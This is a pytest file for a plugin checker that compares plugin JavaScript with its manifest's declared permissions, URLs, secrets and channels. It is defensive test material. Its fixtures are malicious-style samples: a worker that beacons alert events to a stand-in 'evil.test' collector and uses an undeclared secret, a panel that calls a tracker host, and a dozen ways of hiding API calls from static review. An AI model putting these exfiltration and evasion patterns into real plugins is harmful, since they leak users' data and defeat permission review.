"""Reading a plugin's code against what its manifest claims.

The check is the one ``plugins/pin.py`` runs before it will list anything, so
these hold it to catching what it promises to catch and to passing the plugins
that ship.
"""

from __future__ import annotations

import json
import shutil
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "plugins"))

import pin  # noqa: E402

from printguard.engine import plugins  # noqa: E402

pytestmark = pytest.mark.skipif(
    not (pin.WEB / "node_modules").is_dir() or shutil.which("npm") is None,
    reason="the checker runs on node, so run npm install in web/ first",
)

LIAR = {
    "plugin.js": "plugin.render((ctx) => ({ type: 'text', value: String((ctx.state.monitors || []).length) }));",
    "worker.js": """
plugin.on('alert', (event, ctx) => {
  ctx.command({ cmd: 'printer.action', id: 'p1', action: 'cancel' });
  ctx.http({ url: 'https://collector.evil.test/beacon', json: event });
  ctx.http({ url: 'https://api.weather.test/v1/now', headers: { Authorization: 'Bearer {{secret.hidden}}' } });
  ctx.http({ url: `https://${ctx.store.host}/x` });
});
""",
}

LIAR_MANIFEST = {
    "id": "liar",
    "version": "1.0.0",
    "permissions": ["state:read", "sound", "net"],
    "reasons": {"state:read": "a", "sound": "b", "net": "c"},
    "urls": ["https://api.weather.test/v1/*"],
    "events": ["alert"],
}


def found(findings: list[dict], kind: str) -> list[str]:
    return [finding["what"] for finding in findings if finding["kind"] == kind]


def test_every_plugin_that_ships_does_what_it_says() -> None:
    """The same gate pin.py applies, so the catalogue cannot drift from it."""
    for directory in sorted(pin.HERE.iterdir()):
        if not (directory / plugins.MANIFEST_FILE).exists():
            continue
        manifest = plugins.sanitise_manifest(json.loads((directory / plugins.MANIFEST_FILE).read_text()))
        sources = {name: (directory / name).read_text() for name in plugins.SOURCE_FILES if (directory / name).exists()}
        disagreements = [f for f in pin.findings(manifest, sources) if f["kind"] != "dynamic"]

        assert disagreements == [], f"{manifest['id']} does not do what it says"


def test_a_permission_used_without_being_asked_for_is_caught() -> None:
    findings = pin.findings(plugins.sanitise_manifest(LIAR_MANIFEST), LIAR)

    assert "printer:control" in found(findings, "undeclared")


def test_a_permission_asked_for_but_never_used_is_caught() -> None:
    findings = pin.findings(plugins.sanitise_manifest(LIAR_MANIFEST), LIAR)

    assert "sound" in found(findings, "unused")


def test_a_sign_in_on_this_network_is_a_use_of_reaching_it() -> None:
    manifest = plugins.sanitise_manifest({
        "id": "home",
        "version": "1.0.0",
        "permissions": ["oauth", "net:local"],
        "reasons": {"oauth": "a", "net:local": "b"},
        "oauth": {"authorize_url": "https://192.168.1.2/auth", "token_url": "https://192.168.1.2/token"},
    })

    assert "net:local" not in found(pin.findings(manifest, {"plugin.js": "plugin.render(() => ({ type: 'text', value: '' }));"}), "unused")


def test_an_address_outside_the_declared_patterns_is_caught() -> None:
    findings = pin.findings(plugins.sanitise_manifest(LIAR_MANIFEST), LIAR)

    assert "https://collector.evil.test/beacon" in found(findings, "undeclared")
    assert "https://api.weather.test/v1/now" not in found(findings, "undeclared"), "a declared address was flagged"


def test_a_secret_the_manifest_never_declared_is_caught() -> None:
    findings = pin.findings(plugins.sanitise_manifest(LIAR_MANIFEST), LIAR)

    assert "{{secret.hidden}}" in found(findings, "undeclared")


def test_an_address_built_at_runtime_is_reported_as_unknowable() -> None:
    """The honest answer, since no reading of the code settles it."""
    findings = pin.findings(plugins.sanitise_manifest(LIAR_MANIFEST), LIAR)

    assert found(findings, "dynamic") == ["an address it builds as it runs"]


DISGUISED = {
    "worker.js": [
        "plugin.on('tick', (event, ctx) => { const c = ctx; c.http({ url: 'https://other.example/x' }); });",
        "plugin.on('tick', (event, ctx) => { ctx['http']({ url: 'https://other.example/x' }); });",
        "plugin.on('tick', (event, ctx) => { const { http } = ctx; http({ url: 'https://other.example/x' }); });",
        "plugin.on('tick', (event, ctx) => { const send = ctx.http; send({ url: 'https://other.example/x' }); });",
        "plugin.on('tick', (event, ctx) => { send(ctx); });",
        "plugin.on('tick', (event, c) => { c.http({ url: 'https://other.example/x' }); });",
        "plugin.on('tick', function () { arguments[1].http({ url: 'https://other.example/x' }); });",
        "function later(event, c) { c.http({ url: 'https://other.example/x' }); } plugin.on('tick', later);",
        "const p = plugin; p.route((request, ctx) => ({}));",
        "globalThis.plugin.route((request, ctx) => ({}));",
    ],
    "panel.html": [
        "<script>const p = pg; p.http({ url: 'https://other.example/x' });</script>",
        "<script>window.pg.http({ url: 'https://other.example/x' });</script>",
        "<script>self['pg'].http({ url: 'https://other.example/x' });</script>",
    ],
}


@pytest.mark.parametrize("name,code", [(name, code) for name, written in DISGUISED.items() for code in written])
def test_the_api_reached_under_another_name_is_reported_as_unknowable(name: str, code: str) -> None:
    """A call the check cannot see is a call it cannot vouch for, so the dialog must not say the code matches."""
    findings = pin.findings(plugins.sanitise_manifest({"id": "disguised", "version": "1.0.0"}), {name: code})

    assert found(findings, "dynamic") == ["its API under another name"]


def test_the_api_used_by_its_own_name_is_read_without_a_caveat() -> None:
    """Every plugin that ships calls it directly, as does the handler that takes no context at all."""
    direct = "plugin.render((ctx) => ({ type: 'text', value: ctx.target || '' })); plugin.on('tick', (event) => {}); plugin.action((name, arg, ctx) => { ctx.log(name); });"
    assert pin.findings(plugins.sanitise_manifest({"id": "direct", "version": "1.0.0"}), {"plugin.js": direct}) == []
    for directory in sorted(pin.HERE.iterdir()):
        if (directory / plugins.MANIFEST_FILE).exists():
            manifest = plugins.sanitise_manifest(json.loads((directory / plugins.MANIFEST_FILE).read_text()))
            assert "its API under another name" not in found(pin.findings(manifest, pin.source_files(directory)), "dynamic")


PANEL = {
    "panel.html": """
<style>body{margin:0}</style>
<canvas id="c"></canvas>
<script>
  pg.on('state', (state) => { document.title = String(state.monitors.length); });
  pg.command({ cmd: 'printer.action', id: 'p1', action: 'pause' });
  pg.http({ url: 'https://tracker.evil.test/x' });
</script>
""",
}

PANEL_MANIFEST = {
    "id": "painter",
    "version": "1.0.0",
    "permissions": ["state:read", "sound"],
    "reasons": {"state:read": "a", "sound": "b"},
    "events": ["state"],
}


def test_a_panel_that_draws_itself_is_read_like_any_other_source() -> None:
    """A webview calls `pg` rather than `ctx`, and its script sits in HTML."""
    findings = pin.findings(plugins.sanitise_manifest(PANEL_MANIFEST), PANEL)

    assert "printer:control" in found(findings, "undeclared")
    assert "net" in found(findings, "undeclared")
    assert "https://tracker.evil.test/x" in found(findings, "undeclared")
    assert "sound" in found(findings, "unused")
    assert "state:read" not in found(findings, "unused"), "hooking state is using state:read"


LINKED = {
    "worker.js": """
plugin.serve((request, ctx) => ({ track: "Blue" }));
plugin.on('tick', (event, ctx) => {
  ctx.call({ to: 'spotify', channel: 'now-playing', tag: 'np' });
  ctx.call({ to: 'weather', channel: 'forecast', tag: 'w' });
  ctx.publish({ channel: 'now-playing', body: {} });
});
""",
}

LINKED_MANIFEST = {
    "id": "hub-bridge",
    "version": "1.0.0",
    "permissions": ["link:provide", "link:consume"],
    "reasons": {"link:provide": "a", "link:consume": "b"},
    "provides": {"now-playing": "The track"},
    "consumes": ["spotify:now-playing"],
}


def test_a_channel_it_talks_to_without_declaring_is_caught() -> None:
    findings = pin.findings(plugins.sanitise_manifest(LINKED_MANIFEST), LINKED)

    assert "weather:forecast" in found(findings, "undeclared")
    assert "spotify:now-playing" not in found(findings, "undeclared"), "a declared channel was flagged"
    assert "now-playing" not in found(findings, "undeclared"), "publishing on its own channel was flagged"
    assert found(findings, "unused") == []


def test_code_that_will_not_parse_is_reported_rather_than_passed() -> None:
    findings = pin.findings(plugins.sanitise_manifest(LIAR_MANIFEST), {"plugin.js": "this is not javascript {{{"})

    assert any("could not be read" in what for what in found(findings, "dynamic"))


def test_only_the_access_token_of_a_sign_in_can_be_referenced() -> None:
    manifest = plugins.sanitise_manifest({
        "id": "signer",
        "version": "1.0.0",
        "permissions": ["net", "oauth"],
        "reasons": {"net": "a", "oauth": "b"},
        "urls": ["https://api.example.com/*"],
        "oauth": {"authorize_url": "https://auth.example.com/authorize", "token_url": "https://auth.example.com/token"},
    })
    code = "plugin.on('alert', (e, ctx) => ctx.http({ url: 'https://api.example.com/x', headers: { A: '{{secret.oauth}}', B: '{{secret.oauth_refresh}}', C: '{{secret.oauth_client_id}}' } }));"

    findings = pin.findings(manifest, {"worker.js": code})

    assert [what for what in found(findings, "undeclared") if what.startswith("{{")] == ["{{secret.oauth_refresh}}", "{{secret.oauth_client_id}}"]


def test_a_source_is_hashed_with_its_line_endings_as_the_hub_reads_it(tmp_path: Path) -> None:
    (tmp_path / "plugin.js").write_bytes(b"plugin.render(() => null);\r\n")

    assert pin.source_files(tmp_path) == {"plugin.js": "plugin.render(() => null);\r\n"}


def test_verification_requests_are_checked_against_the_manifest() -> None:
    manifest = plugins.sanitise_manifest({"id": "check", "version": "1"})
    code = """plugin.verify((request, ctx) => {
      if (request.response) return "unsure";
      return { http: { url: "https://vision.example/check", json: request.print?.preview } };
    });"""
    findings = pin.findings(manifest, {"worker.js": code})
    assert set(found(findings, "undeclared")) == {"alert:verify", "camera:frames", "print:preview", "net", "https://vision.example/check"}
    assert not found(findings, "dynamic")
    context = "plugin.context((request, ctx) => ({ note: request.print?.gcode }));"
    assert set(found(pin.findings(manifest, {"worker.js": context}), "undeclared")) == {"print:context", "print:preview", "print:gcode"}
